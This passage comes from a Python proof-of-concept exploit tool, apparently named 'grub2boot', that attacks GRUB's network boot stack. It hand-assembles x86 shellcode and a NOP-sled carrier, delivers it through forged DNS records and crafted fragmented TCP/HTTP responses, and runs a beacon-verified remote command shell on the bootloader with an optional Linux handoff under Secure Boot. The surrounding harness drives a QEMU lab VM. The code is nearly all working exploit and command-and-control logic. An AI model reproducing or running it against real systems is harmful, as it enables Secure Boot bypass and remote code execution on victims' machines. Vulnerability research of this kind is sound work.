    h += b"\x74\x05"
    guard_jmp = len(h); h += b"\xe9\x00\x00\x00\x00"

    h += b"\x8b\x06"
    h += b"\x25\xff\xff\x7f\x00"
    f0 = len(h); h += b"\x3c\x09\x74\x1a"
    f1 = len(h); h += b"\x3c\x0a\x74\x16"
    f2 = len(h); h += b"\x3c\x0d\x74\x12"
    f3 = len(h); h += b"\x3c\x20\x72\x08"
    f4 = len(h); h += b"\x3c\x7f\x72\x0a"
    reject_label = len(h)
    h += b"\xb0\x3f"
    accept_label = len(h)

    h += b"\x41\x0f\xb6\x54\x24" + struct.pack("<b", WR_OFF)
    h += b"\x41\x88\x04\x14"
    h += b"\xfe\xc2"
    h += b"\x41\x88\x54\x24" + struct.pack("<b", WR_OFF)

    h += b"\x3c\x0a"
    je_flush = len(h); h += b"\x74\x00"
    h += b"\x41\x80\x7c\x24" + struct.pack("<b", WR_OFF) + b"\x26"
    je_full = len(h); h += b"\x74\x00"
    jmp_done = len(h); h += b"\xeb\x00"

    flush_label = len(h)
    h += b"\x41\xc6\x44\x24" + struct.pack("<b", SENDING) + b"\x01"

    h += _r12(0x8d, DATA_OFF, 0xbc)

    h += b"\x41\x0f\xb6\x44\x24" + struct.pack("<b", WR_OFF)
    h += b"\x88\x47\x13"

    h += b"\xfe\x47\x12"

    h += b"\x4c\x89\xe6"
    h += b"\x48\x8d\x7f\x16"
    h += b"\x41\x0f\xb6\x4c\x24" + struct.pack("<b", WR_OFF)
    h += b"\xfc"
    h += b"\xf3\xa4"

    h += b"\x49\x8b\xbc\x24" + struct.pack("<i", META_CARD)
    h += _r12(0x8d, NB_OFF, 0xb4)
    h += b"\x41\xff\x94\x24" + struct.pack("<i", META_SEND)

    h += b"\x66\x41\xc7\x44\x24" + struct.pack("<b", WR_OFF) + b"\x00\x00"

    done_label = len(h)
    h += b"\x41\x5c"
    h += b"\xc3"

    _patch_rel8(h, je_flush, flush_label)
    _patch_rel8(h, je_full, flush_label)
    _patch_rel8(h, jmp_done, done_label)
    _patch_rel32(h, guard_jmp, done_label)
    _patch_rel8(h, f0 + 2, accept_label)
    _patch_rel8(h, f1 + 2, accept_label)
    _patch_rel8(h, f2 + 2, accept_label)
    _patch_rel8(h, f3 + 2, reject_label)
    _patch_rel8(h, f4 + 2, accept_label)

    return bytes(h)


def _patch_rel8(code, insn_off, target_off):
    disp = target_off - insn_off - 2
    if not -128 <= disp < 128: raise ProtocolError("rel8 branch out of range")
    code[insn_off + 1] = disp & 0xFF

def _patch_rel32(code, insn_off, target_off):
    disp = target_off - insn_off - 5
    struct.pack_into("<i", code, insn_off + 1, disp)


def fragment_candidate(options, payload):
    padded = payload + b"\x90" * (-(20 + len(options) + len(payload)) & 7)
    controlled = (
        bytes([4, 2])
        + options
        + padded
    )
    return controlled, padded


def fragmented_tcp_response(request, sequence, ack, flags, options, payload):
    _, padded = fragment_candidate(options, payload)
    frame = tcp_response(request, sequence, ack, flags, options, padded)

    def with_fragment(value):
        result = bytearray(frame)
        struct.pack_into("!H", result, 20, value)
        struct.pack_into("!H", result, 24, 0)
        header_length = (result[14] & 15) * 4
        struct.pack_into("!H", result, 24, _chk(result[14:14 + header_length]))
        return bytes(result)

    more = with_fragment(0x2000)
    terminal = with_fragment(0)
    return [more] * 4 + [terminal] * 2


def carrier(image, profile, session_word=0x47324231):
    source, internal, external, mm_slot, ml_slot, send_value, nb_alloc_slot, nb_free_slot, xputs_slot = derive(image)
    stage = build_stage(internal, external, mm_slot,
                        int(profile["forged_cells"], 0),
                        int(profile["alloc_magic"], 0))
    if sha256_bytes(stage) != profile["stage_sha256"]:
        raise ProtocolError(f"stage SHA-256 mismatch")

    hook = _build_capture_hook()
    hook_len_val = len(hook)
    main_stage_start = REST_END - HEADER_LENGTH

    prelim = build_preamble(send_value, ml_slot, 0,
                            nb_alloc_slot, nb_free_slot, xputs_slot,
                            to_delta=TO_BSS_DELTA,
                            hook_rbx_offset=0, hook_len=hook_len_val,
                            frame_rbx_offset=0, frame_len_a=0, frame_len_b=0,
                            session_word=session_word)
    preamble_size = len(prelim)
    padding1 = max(0, main_stage_start - (65 + preamble_size))
    hook_off = 65 + preamble_size + padding1 + 415 + 448
    hook_rbx_offset = hook_off - 72

    preamble = build_preamble(send_value, ml_slot, 0,
                              nb_alloc_slot, nb_free_slot, xputs_slot,
                              to_delta=TO_BSS_DELTA,
                              hook_rbx_offset=hook_rbx_offset,
                              hook_len=hook_len_val,
                              frame_rbx_offset=0, frame_len_a=0, frame_len_b=0,
                              session_word=session_word)

    payload = (b"\x90" * 65 + preamble + b"\x90" * padding1 + stage
               + bytes(source) + hook)

    entry_index_for_preamble = main_stage_start
    relative = REST_END - (entry_index_for_preamble + 5)
    options = b"\x01" * 11 + b"\xe9" + struct.pack("<i", relative) + b"\x90" * 20
    return options, payload, stage



def _dns_name(value):
    return b"".join(bytes([len(part)]) + part.encode() for part in value.split(".")) + b"\0"

def _dns_record(owner, kind, value):
    return _dns_name(owner) + struct.pack(">HHIH", kind, 1, 0, len(value)) + value

def dns_reply(txid, trigger, server_ip, forged_cells, alloc_magic):
    forged_owner = "poc" if trigger else "zzz"
    answers = [
        _dns_record("poc", 1, socket.inet_aton(server_ip)),
        _dns_record(forged_owner, 28, struct.pack("<QQ", forged_cells, alloc_magic)),
        _dns_record("a", 5, _dns_name("poc")),
        _dns_record("b", 5, _dns_name("a")),
        _dns_record("poc", 5, _dns_name("b")),
    ]
    return struct.pack(">HHHHHH", txid, 0x8000, 0, len(answers), 0, 0) + b"".join(answers)

def parse_dns_query(data):
    if len(data) < 17: return None
    txid, flags, qs, an, au, ad = struct.unpack_from(">HHHHHH", data)
    if flags & 0x8000 or qs != 1 or an or au or ad: return None
    labels = []; offset = 12
    while offset < len(data) and data[offset]:
        n = data[offset]; offset += 1
        if offset + n > len(data): return None
        labels.append(data[offset:offset+n].decode("ascii","replace"))
        offset += n
    if offset + 5 > len(data): return None
    return txid, ".".join(labels)

def _chk(data):
    data += b"\0" if len(data) & 1 else b""
    total = sum(struct.unpack(f"!{len(data)//2}H", data))
    total = (total & 0xFFFF) + (total >> 16)
    total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF

def tcp_response(request, seq, ack, flags, options=b"", payload=b""):
    ipl = (request[14] & 15) * 4; tco = 14 + ipl
    sp = struct.unpack_from("!H", request, tco)[0]
    sm, dm = request[6:12], request[0:6]
    sip, dip = request[26:30], request[30:34]
    tcp = bytearray(struct.pack("!HHIIBBHHH", 80, sp, seq, ack,
                                (20 + len(options)) // 4 << 4, flags, 8192, 0, 0))
    tcp += options + payload
    psh = dip + sip + struct.pack("!BBH", 0, 6, len(tcp))
    struct.pack_into("!H", tcp, 16, _chk(psh + tcp))
    ip = bytearray(struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20+len(tcp),
                                0x1337, 0x4000, 64, 6, 0, dip, sip))
    struct.pack_into("!H", ip, 10, _chk(ip))
    return sm + dm + b"\x08\x00" + ip + tcp

def parse_target_tcp(frame, target_mac, target_ip):
    if len(frame) < 54 or frame[6:12] != target_mac or frame[12:14] != b"\x08\x00":
        return None
    if frame[23] != 6 or socket.inet_ntoa(frame[26:30]) != target_ip: return None
    ipl = (frame[14] & 15) * 4; tco = 14 + ipl
    if len(frame) < tco + 20: return None
    tcl = (frame[tco + 12] >> 4) * 4
    sp, dp, sq, ak = struct.unpack_from("!HHII", frame, tco)
    flags = frame[tco + 13]
    pl = max(0, struct.unpack_from("!H", frame, 16)[0] - ipl - tcl)
    payload = frame[tco + tcl:tco + tcl + pl]
    return {"source_port": sp, "destination_port": dp, "sequence": sq,
            "acknowledgement": ak, "flags": flags, "payload": payload,
            "payload_length": pl}

def rotr64(value, count):
    return ((value >> count) | (value << (64 - count))) & 0xFFFFFFFFFFFFFFFF

def validate_beacon(frame, target_mac, stage_sent, inbound_frames):
    reasons = []
    if len(frame) != 60: reasons.append("length")
    if frame[0:6] != BROADCAST: reasons.append("destination")
    if frame[6:12] != target_mac: reasons.append("source")
    if frame[12:14] != BEACON_ETHERTYPE: reasons.append("ethertype")
    if not stage_sent: reasons.append("before-stage")
    if len(frame) < 60: return None, reasons
    challenge = frame[14:30]
    counter = struct.unpack_from("<Q", frame, 30)[0]
    tag = struct.unpack_from("<Q", frame, 38)[0]
    expected = rotr64(struct.unpack_from("<Q", challenge)[0] ^
                      struct.unpack_from("<Q", challenge, 8)[0] ^ counter, 17)
    if challenge != BEACON_CHALLENGE: reasons.append("challenge")
    if counter == 0: reasons.append("counter")
    if tag != expected: reasons.append("tag")
    if any(frame[46:60]): reasons.append("padding")
    proof_tuple = frame[14:46]
    if any(proof_tuple in inp for inp in inbound_frames): reasons.append("reflected")
    return (counter, tag), reasons

def http_packet(body):
    if body is None:
        return b"HTTP/1.0 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
    return (b"HTTP/1.0 200 OK\r\nContent-Length: " + str(len(body)).encode() +
            b"\r\nConnection: close\r\n\r\n" + body)



def shell_cmd_script(challenge, positive):
    proof = "proof" if positive else "check"
    lines = [f"set c={challenge}", f"cat (http,poc)/{proof}/$c"]
    if positive:
        lines.extend([
            "echo G2B_SHELL_INIT",
            "set g2b_seq=0",
            "while sleep 1; do",
            "  source (http,poc)/poll/$c/$g2b_seq",
            "done",
            "echo G2B_SHELL_EXIT",
            "source (http,poc)/handoff/$c",
        ])
    else:
        lines.extend([
            f"cat (http,poc)/c1/{challenge}",
            f"cat (http,poc)/c2/{challenge}",
            "echo G2B_CTL_DONE",
        ])
    return ("\n".join(lines) + "\n").encode()


class ShellCtrl:
    def __init__(self, challenge):
        self.challenge = challenge
        self.cmds = {}
        self._next_seq = 0
        self._served = -1
        self.beacon_time = None

    def beacon(self): self.beacon_time = time.time()

    def queue(self, text, exit_cmd=False, sequence=None):
        if sequence is not None and sequence != self._next_seq:
            raise ProtocolError(f"unexpected command sequence: {sequence}")
        seq = self._next_seq; self.cmds[seq] = (text, exit_cmd, time.time())
        self._next_seq += 1; return seq

    def get(self, seq):
        if seq in self.cmds and seq > self._served:
            c = self.cmds[seq]; self._served = seq
            return c[0], c[1]
        return None

    @property
    def beacons(self): return self.beacon_time is not None

    @property
    def next_seq(self): return self._served + 1


def shell_body(path, challenge, positive, ctrl):
    if path == "/cmd": return shell_cmd_script(challenge, positive)
    if path == f"/proof/{challenge}": return f"echo G2B_HTTP_OK:{challenge}\n".encode()
    if path == f"/check/{challenge}": return f"echo CTL_HTTP_NO:{challenge}\n".encode()
    if not positive:
        for p, m in (("/c1", "CTL_ROUND1"), ("/c2", "CTL_ROUND2")):
            if path == f"{p}/{challenge}":
                return f"echo {m}:{challenge}\n".encode()
        return None
    if path.startswith(f"/poll/{challenge}/"):
        seq_str = path.rsplit("/", 1)[-1]
        try: seq = int(seq_str)
        except: return None
        pending = ctrl.get(seq)
        if pending is None:
            return f"# G2B_WAIT:{challenge}:{seq}   \n".encode()
        cmd, is_exit = pending
        if is_exit:
            return (f"echo G2B_EXIT:{challenge}\n"
                    f"break\n").encode()
        return (f"echo G2B_CMD_BEGIN:{challenge}:{seq}\n"
                f"{cmd}\n"
                f"echo G2B_CMD_END:{challenge}:{seq}\n"
                f"set g2b_seq={seq + 1}\n").encode()
    if positive and ctrl.beacons:
        if path == f"/handoff/{challenge}":
            if hasattr(shell_cmd_script, 'os_handoff') and shell_cmd_script.os_handoff:
                return (f"echo G2B_PRE_LINUX\n"
                        f"linux /vmlinuz console=ttyS0 g2b.session={challenge}\n"
                        f"echo G2B_LINUX_LOADED\n"
                        f"initrd /initrd.img\n"
                        f"echo G2B_INITRD_LOADED\n"
                        f"boot\n").encode()
            else:
                return f"echo G2B_NO_HANDOFF\n".encode()
    return None



def qemu_stop(proc):
    if proc is None or proc.poll() is not None: return
    try: os.killpg(proc.pid, signal.SIGTERM)
    except ProcessLookupError: return
    try: proc.wait(timeout=3)
    except subprocess.TimeoutExpired:
        try: os.killpg(proc.pid, signal.SIGKILL)
        except ProcessLookupError: pass
        proc.wait(timeout=3)


def select_vnc_serial(sock):
    def receive(size):
        data = bytearray()
        while len(data) < size:
            part = sock.recv(size - len(data))
            if not part:
                raise ProtocolError("VNC closed during console selection")
            data.extend(part)
        return bytes(data)

    version = receive(12)
    if not version.startswith(b"RFB 003."):
        raise ProtocolError("unsupported VNC protocol")
    sock.sendall(b"RFB 003.008\n")
    count = receive(1)[0]
    if count == 0:
        length = struct.unpack(">I", receive(4))[0]
        raise ProtocolError(f"VNC refused connection: {receive(min(length, 256))!r}")
    methods = receive(count)
    if 1 not in methods:
        raise ProtocolError("VNC console selection requires local no-auth access")
    sock.sendall(b"\x01")
    if receive(4) != b"\x00\x00\x00\x00":
        raise ProtocolError("VNC console selection authentication failed")
    sock.sendall(b"\x01")
    header = receive(24)
    name_length = struct.unpack_from(">I", header, 20)[0]
    if name_length > 4096:
        raise ProtocolError("invalid VNC desktop name length")
    receive(name_length)
    for down, keysym in ((1, 0xffe3), (1, 0xffe9), (1, 0x32),
                         (0, 0x32), (0, 0xffe9), (0, 0xffe3)):
        sock.sendall(struct.pack(">BBHI", 4, down, 0, keysym))
    time.sleep(0.1)


class RunContext:
    def __init__(self, output_dir, profile, args):
        self.epoch = Path(output_dir)
        if not self.epoch.exists():
            self.epoch.mkdir(parents=True, exist_ok=True)
        self.profile = profile
        self.args = args
        self.mode = "positive"
        self.tap = None
        self.rule = None
        self.procs = []
        self.streams = []
        self.tap_ok = False
        self.rule_ok = False
        self.server_proc = None
        self.qemu = None
        self.challenge = secrets.token_hex(16)
        self.session_word = struct.unpack("<Q", bytes.fromhex(self.challenge)[:8])[0]
        self.stage_sent = False
        self.beacon_seen = False
        self.ctrl = ShellCtrl(self.challenge)
        self.out_frames = 0
        self.out_bytes = 0
        self.max_seq = 0
        self.command_seq = 0
        self.sigint_count = 0
        self.result_data = {}
        self.demo_child = getattr(args, "demo_child", False)

    @property
    def esp(self): return self.epoch / "esp"

    @property
    def boot(self): return self.esp / "EFI/BOOT"

    def setup_esp(self):
        self.boot.mkdir(parents=True, exist_ok=True)
        (self.esp / "grub").mkdir()
        for src, dst in ((self.args.shim, self.boot / "BOOTX64.EFI"),
                         (self.args.grub, self.boot / "grubx64.efi"),
                         (self.args.mm, self.boot / "mmx64.efi")):
            dst.write_bytes(src.read_bytes())
        if getattr(self.args, 'os_handoff', False):
            for f, argname in (("vmlinuz", "kernel"), ("initrd.img", "initrd")):
                src = getattr(self.args, argname, None)
                if src is None:
                    raise ProtocolError(f"--os-handoff requires --{argname}")
                (self.esp / f).write_bytes(src.read_bytes())
        (self.epoch / "vars.fd").write_bytes(self.args.vars_template.read_bytes())
        config = (f"serial --unit=0 --speed=115200\nterminal_output serial\n"
                  f"set pager=0\necho CHANNEL_START\n"
                  f"echo lockdown=$lockdown shim_lock=$shim_lock\n"
                  f"net_add_addr test efinet0 {self.args.target_ip}\n"
                  f"net_add_dns {self.args.server_ip} --only-ipv4\nsleep 1\n"
                  f"source (http,poc)/cmd\necho AFTER_SOURCE\n"
                  f"echo CHANNEL_END\nsleep 2\nhalt\n").encode()
        (self.boot / "grub.cfg").write_bytes(config)
        (self.esp / "grub/grub.cfg").write_bytes(config)

    def setup_network(self):
        self.tap = f"g2b{os.getpid()%100000:05d}{secrets.randbelow(1000):03d}"[:15]
        comment = f"grub2boot-{os.getpid()}"
        self.rule = ["iptables","-I","OUTPUT","1","-o",self.tap,"-d",self.args.target_ip,
                     "-p","tcp","--sport","80","-m","comment","--comment",comment,"-j","DROP"]
        subprocess.run(["ip","tuntap","add","dev",self.tap,"mode","tap"], check=True)
        self.tap_ok = True
        subprocess.run(["ip","addr","add",f"{self.args.server_ip}/24","dev",self.tap], check=True)
        subprocess.run(["ip","link","set",self.tap,"up"], check=True)
        subprocess.run(self.rule, check=True); self.rule_ok = True

    def spawn(self, cmd, so, se):
        s1 = (self.epoch / so).open("wb"); s2 = (self.epoch / se).open("wb")
        self.streams.extend((s1, s2))
        p = subprocess.Popen(cmd, stdout=s1, stderr=s2, start_new_session=True)
        self.procs.append(p); return p

    def start_capture(self):
        cp = self.spawn(["tcpdump","-i",self.tap,"-s","0","--time-stamp-precision=nano",
                         "-U","-w",str(self.epoch/"epoch.pcap")], "tcpdump.stdout","tcpdump.stderr")
        dl = time.monotonic() + 10
        while time.monotonic() < dl:
            p = self.epoch / "epoch.pcap"
            if p.exists() and p.stat().st_size >= 24: return
            if cp.poll() is not None: raise ProtocolError("capture exited")
            time.sleep(0.05)
        raise ProtocolError("capture did not become ready")

    def start_server(self):
        rf = self.epoch / "ready.json"
        handoff_flag = ["--os-handoff"] if getattr(self.args, 'os_handoff', False) else []
        self.server_proc = self.spawn(
            [sys.executable, str(Path(__file__).resolve()),
             "_serve","--profile",self.args.profile,"--interface",self.tap,
             "--server-ip",self.args.server_ip,"--target-ip",self.args.target_ip,
             "--target-mac",self.args.target_mac,"--grub",str(self.args.grub),
             "--firmware",str(self.args.firmware),"--mode",self.mode,
             "--ready-file",str(rf),"--output",str(self.epoch)] + handoff_flag,
            "server.log","server.stderr")
        dl = time.monotonic() + 10
        while time.monotonic() < dl:
            if rf.exists(): break
            if self.server_proc.poll() is not None:
                raise ProtocolError("server exited before ready")
            time.sleep(0.05)
        dl_c = time.monotonic() + 10
        while time.monotonic() < dl_c:
            cf = self.epoch / "challenge.txt"
            if cf.exists(): break
            time.sleep(0.1)
        if (self.epoch / "challenge.txt").exists():
            self.challenge = (self.epoch / "challenge.txt").read_text().strip()
        if rf.exists() and not self.demo_child:
            ready = json.loads(rf.read_text())
            print(f"input: challenge={ready['challenge']} carrier_sha256={ready['carrier_sha256']}",
                  flush=True)

    def start_qemu(self):
        pf = EMBEDDED[self.args.profile]
        port = getattr(self.args, 'vnc', None)
        display = ["-display", f"vnc=127.0.0.1:{port - 5900}"] if port is not None else ["-display", "none"]
        serial = (["-chardev", f"vc,id=g2bserial,logfile={self.epoch/'serial.log'}",
                   "-serial", "chardev:g2bserial"] if port is not None else
                  ["-serial", f"file:{self.epoch/'serial.log'}"])
        qemu_args = [self.args.qemu_bin,
            "-machine",f"{pf['machine']},smm=on,accel={pf['accelerator']}",
            "-m",f"{pf['memory_mib']}M",
            "-global","driver=cfi.pflash01,property=secure,value=on",
            "-drive",f"if=pflash,format=raw,unit=0,readonly=on,file={self.args.firmware}",
            "-drive",f"if=pflash,format=raw,unit=1,file={self.epoch/'vars.fd'}",
            "-drive",f"format=raw,file=fat:rw:{self.esp}",
            "-netdev",f"tap,id=n0,ifname={self.tap},script=no,downscript=no",
            "-device",f"{pf['nic']},netdev=n0,mac={self.args.target_mac}",
            *display,
            "-monitor","none",
            *serial,
            "-debugcon",f"file:{self.epoch/'debug.log'}",
            "-global","isa-debugcon.iobase=0xe9",
            "-no-reboot","-no-shutdown"]
        self.qemu = self.spawn(qemu_args, "qemu.stdout","qemu.stderr")
        if self.mode == "positive":
            print("VM booting", flush=True)
        if port is not None:
            deadline = time.monotonic() + 10
            while time.monotonic() < deadline:
                if self.qemu.poll() is not None:
                    raise ProtocolError("QEMU exited before VNC became ready")
                try:
                    with socket.create_connection(("127.0.0.1", port), timeout=0.2) as viewer:
                        viewer.settimeout(2)
                        select_vnc_serial(viewer)
                        break
                except OSError:
                    time.sleep(0.05)
            else:
                raise ProtocolError(f"VNC did not become ready on 127.0.0.1:{port}")
            print(f"VNC ready: 127.0.0.1:{port} (target serial)", flush=True)

    def wait_for_beacon(self, timeout=30):
        server_log = self.epoch / "server.log"
        dl = time.monotonic() + timeout
        seen = set()
        while time.monotonic() < dl:
            if server_log.exists():
                txt = server_log.read_text()
                for marker, label in (("DNS_QUERY ", "GRUB network fetch observed"),
                                      ("CARRIER_SENT", "carrier sent")):
                    if marker in txt and marker not in seen:
                        print(label, flush=True)
                        seen.add(marker)
                if "BEACON counter=" in txt:
                    self.beacon_seen = True
                    print("fresh execution beacon verified", flush=True)
                    return True
            if self.qemu.poll() is not None:
                raise ProtocolError("QEMU exited before beacon")
            if self.server_proc.poll() is not None:
                raise ProtocolError("controller exited before beacon")
            time.sleep(0.2)
        return False

    def wait_for_shell(self, timeout=30):
        output = self.epoch / "reconstructed.txt"
        serial = self.epoch / "serial.log"
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            if serial.exists() and b"Exception Type" in serial.read_bytes():
                raise ProtocolError("target exception before shell initialization")
            if output.exists():
                data = output.read_bytes()
                if (f"G2B_HTTP_OK:{self.challenge}".encode() in data and
                        b"G2B_SHELL_INIT" in data):
                    return
            if self.qemu.poll() is not None:
                raise ProtocolError("QEMU exited before shell initialization")
            if self.server_proc.poll() is not None:
                raise ProtocolError("controller exited before shell initialization")
            time.sleep(0.1)
        raise ProtocolError("shell initialization timed out")

    def send_command(self, cmd, exit_cmd=False):
        queue_dir = self.epoch / "command-queue"
        queue_dir.mkdir(exist_ok=True)
        sequence = self.command_seq
        record = {"challenge": self.challenge, "command": cmd,
                  "seq": sequence, "exit": exit_cmd}
        temporary = queue_dir / f".{sequence:08d}.json"
        destination = queue_dir / f"{sequence:08d}.json"
        temporary.write_text(json.dumps(record, sort_keys=True) + "\n")
        os.replace(temporary, destination)
        self.command_seq += 1
        return sequence

    def wait_for_command(self, sequence, timeout=30):
        marker = f"G2B_CMD_END:{self.challenge}:{sequence}".encode()
        output = self.epoch / "reconstructed.txt"
        serial = self.epoch / "serial.log"
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            if output.exists() and marker in output.read_bytes():
                return
            if serial.exists() and b"Exception Type" in serial.read_bytes():
                raise ProtocolError(f"target exception during command {sequence}")
            if self.qemu.poll() is not None:
                raise ProtocolError("QEMU exited before command completion")
            if self.server_proc.poll() is not None:
                raise ProtocolError("controller exited before command completion")
            time.sleep(0.05)
        raise ProtocolError(f"command {sequence} timed out")

    def print_command_output(self, sequence):
        data = (self.epoch / "reconstructed.txt").read_bytes()
        start = f"G2B_CMD_BEGIN:{self.challenge}:{sequence}".encode()
        end = f"G2B_CMD_END:{self.challenge}:{sequence}".encode()
        begin = data.find(start)
        if begin < 0:
            raise ProtocolError(f"network output missing command start {sequence}")
        line_end = data.find(b"\n", begin + len(start))
        finish = data.find(end, line_end + 1)
        if line_end < 0 or finish < 0:
            raise ProtocolError(f"network output incomplete for command {sequence}")
        body = data[line_end + 1:finish].strip(b"\r\n")
        if body:
            print(body.decode("utf-8", "replace"), flush=True)

    def wait_for_completion(self, max_seconds=90):
        dl = time.monotonic() + max_seconds
        serial = self.epoch / "serial.log"
        while time.monotonic() < dl:
            ser = serial.read_bytes() if serial.exists() else b""
            if b"CHANNEL_END" in ser: time.sleep(2); return "complete"
            if any(m in ser for m in (b"Verification failed", b"Security Violation",
                                       b"Aborted.", b"Exception Type",
                                       b"out of range")): time.sleep(2); return "exception"
            if getattr(self.args, 'os_handoff', False) and all(m in ser for m in (
                    b"Linux version", f"g2b.session={self.challenge}".encode(),
                    b"UEFI Secure Boot is enabled",
                    f"G2B_OS_HANDOFF_OK:{self.challenge}".encode())):
                return "handoff"
            if self.qemu.poll() is not None: return "qemu_exit"
            if self.server_proc.poll() is not None: return "server_exit"
            time.sleep(0.1)
        return "timeout"

    def cleanup(self):
        for proc in reversed(self.procs):
            try: qemu_stop(proc)
            except: pass
        for s in self.streams:
            try: s.close()
            except: pass
        if self.rule_ok and self.rule:
            remove = self.rule.copy(); remove[1] = "-D"; remove.pop(3)
            subprocess.run(remove, capture_output=True, timeout=5)
        if self.tap_ok and self.tap:
            for cmd in (["ip","link","set",self.tap,"down"],
                        ["ip","tuntap","del","dev",self.tap,"mode","tap"]):
                subprocess.run(cmd, capture_output=True, timeout=5)

    def refresh_server_result(self):
        if self.server_proc is not None and self.server_proc.poll() is None:
            try:
                os.killpg(self.server_proc.pid, signal.SIGTERM)
                self.server_proc.wait(timeout=3)
            except (ProcessLookupError, subprocess.TimeoutExpired):
                pass

    def result(self):
        r = {"profile": self.args.profile, "challenge": self.challenge,
             "beacon": self.beacon_seen, "output_frames": self.out_frames,
             "output_bytes": self.out_bytes, "max_seq": self.max_seq,
             "protocol_errors": []}
        server_result = self.epoch / "server-result.json"
        if server_result.exists():
            r.update(json.loads(server_result.read_text()))
        else:
            r["server_result_missing"] = True
        capture = self.epoch / "epoch.pcap"
        r["capture_present"] = capture.exists() and capture.stat().st_size > 24
        rec = self.epoch / "reconstructed.txt"
        if rec.exists():
            r["reconstructed_bytes"] = rec.stat().st_size
            text = rec.read_bytes()
            r["http_ok"] = b"G2B_HTTP_OK:" in text
            r["shell_init"] = b"G2B_SHELL_INIT" in text
            r["exit"] = b"G2B_EXIT:" in text or b"G2B_SHELL_EXIT" in text
        ser = self.epoch / "serial.log"
        if ser.exists():
            s = ser.read_bytes()
            r["channel_end"] = b"CHANNEL_END" in s
            r["exception"] = any(marker in s for marker in (
                b"Exception", b"Verification failed", b"Security Violation",
                b"Aborted.", b"out of range"))
            r["linux_version"] = b"Linux version" in s
            r["kernel_session"] = f"g2b.session={self.challenge}".encode() in s
            r["secure_boot"] = b"UEFI Secure Boot is enabled" in s
            r["init_session"] = f"G2B_OS_HANDOFF_OK:{self.challenge}".encode() in s
            r["control_proofs"] = all(f"{name}:{self.challenge}".encode() in s for name in (
                "CTL_HTTP_NO", "CTL_ROUND1", "CTL_ROUND2"))
        return r


def run_control(args, profile):
    ctx = RunContext(args.output, profile, args)
    ctx.mode = "control"
    try:
        ctx.setup_esp()
        ctx.setup_network()
        ctx.start_capture()
        ctx.start_server()
        ctx.start_qemu()
        result = ctx.wait_for_completion(args.max_seconds)
        ctx.result_data = {"result": result}
    finally:
        ctx.refresh_server_result()
        ctx.cleanup()
    return ctx


def run_shell(args, profile, interactive=True):
    ctx = RunContext(args.output, profile, args)
    ctx.mode = "positive"
    handoff = getattr(args, 'os_handoff', False)

    batch_commands = []
    if hasattr(args, 'commands'):
        for cmd in args.commands:
            batch_commands.append((cmd, False))
    completed = 0

    try:
        ctx.setup_esp()
        ctx.setup_network()
        ctx.start_capture()
        ctx.start_server()
        ctx.start_qemu()

        if not ctx.wait_for_beacon():
            raise ProtocolError("beacon not received within timeout")
        ctx.wait_for_shell()
        print(f"GRUB command channel ready: {ctx.challenge}", flush=True)

        if batch_commands:
            for i, (cmd, is_exit) in enumerate(batch_commands):
                sequence = ctx.send_command(cmd, is_exit)
                ctx.wait_for_command(sequence)
                ctx.print_command_output(sequence)
                completed += 1
            if handoff:
                ctx.send_command("echo G2B_HANDOFF:", exit_cmd=True)
            else:
                ctx.send_command("echo G2B_EXIT:", exit_cmd=True)
        elif interactive:
            class GracefulInterrupt(Exception):
                pass

            def on_sigint(signum, frame):
                ctx.sigint_count += 1
                if ctx.sigint_count >= 2:
                    print("\naborted", file=sys.stderr)
                    raise KeyboardInterrupt()
                print("\ngraceful teardown requested", file=sys.stderr)
                if handoff:
                    ctx.send_command("echo G2B_HANDOFF:", exit_cmd=True)
                else:
                    ctx.send_command("echo G2B_EXIT:", exit_cmd=True)
                raise GracefulInterrupt()

            orig_sigint = signal.signal(signal.SIGINT, on_sigint)
            try:
                try:
                    while True:
                        try:
                            cmd = input(colorize("grub2boot> ", "1;36")).strip()
                        except EOFError:
                            cmd = "exit"
                        if cmd.lower() == "exit":
                            if handoff:
                                ctx.send_command("echo G2B_HANDOFF:", exit_cmd=True)
                            else:
                                ctx.send_command("echo G2B_EXIT:", exit_cmd=True)
                            print("exit sent", file=sys.stderr)
                            break
                        if not cmd: continue
                        sequence = ctx.send_command(cmd)
                        ctx.wait_for_command(sequence)
                        ctx.print_command_output(sequence)
                        completed += 1
                except GracefulInterrupt:
                    pass
            finally:
                signal.signal(signal.SIGINT, orig_sigint)
                ctx.sigint_count = 0

        result = ctx.wait_for_completion(args.max_seconds)
        if result == "handoff":
            print("signed Linux handoff verified", flush=True)
            if getattr(args, "vnc", None) is not None and ctx.qemu.poll() is None:
                print("VNC closes in 5 seconds", flush=True)
                time.sleep(5)
        ctx.result_data = {"result": result, "commands_completed": completed}
    finally:
        ctx.refresh_server_result()
        ctx.cleanup()
    return ctx



def serve(args, profile):
    if hasattr(args, 'os_handoff') and args.os_handoff:
        shell_cmd_script.os_handoff = True
    target_mac = bytes.fromhex(args.target_mac.replace(":", ""))
    if len(target_mac) != 6: raise ProtocolError("target MAC must contain 6 octets")
    challenge = secrets.token_hex(16)
    stop = [False]
    signal.signal(signal.SIGTERM, lambda *_: stop.__setitem__(0, True))
    signal.signal(signal.SIGINT, lambda *_: stop.__setitem__(0, True))

    image = args.grub.read_bytes()
    session_word = struct.unpack("<Q", bytes.fromhex(challenge)[:8])[0]
    options, payload, stage = carrier(image, profile, session_word=session_word)
    if args.output:
        output = Path(args.output)
        output.mkdir(parents=True, exist_ok=True)
        (output / "carrier.bin").write_bytes(payload)
        (output / "tcp-options.bin").write_bytes(options)
    inbound = []; stage_sent = False; beacon_seen = False
    dns_count = 0; ctrl = ShellCtrl(challenge)

    out_fh = None
    out_path = Path(args.output) / "reconstructed.txt" if hasattr(args, 'output') and args.output else None
    if out_path:
        out_path.parent.mkdir(parents=True, exist_ok=True)
        out_fh = open(str(out_path), "wb")
    expected_session = bytes.fromhex(challenge)
    first_sequence = (bytes.fromhex(challenge)[4] + 1) & 0xff
    stats = {"frame_count": 0, "total_bytes": 0, "max_seq": 0,
             "out_fh": out_fh, "seen": False, "expected_seq": first_sequence,
             "protocol_errors": []}

    with (socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as dns,
          socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3)) as raw):
        dns.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        dns.bind((args.server_ip, 53)); dns.setblocking(False)
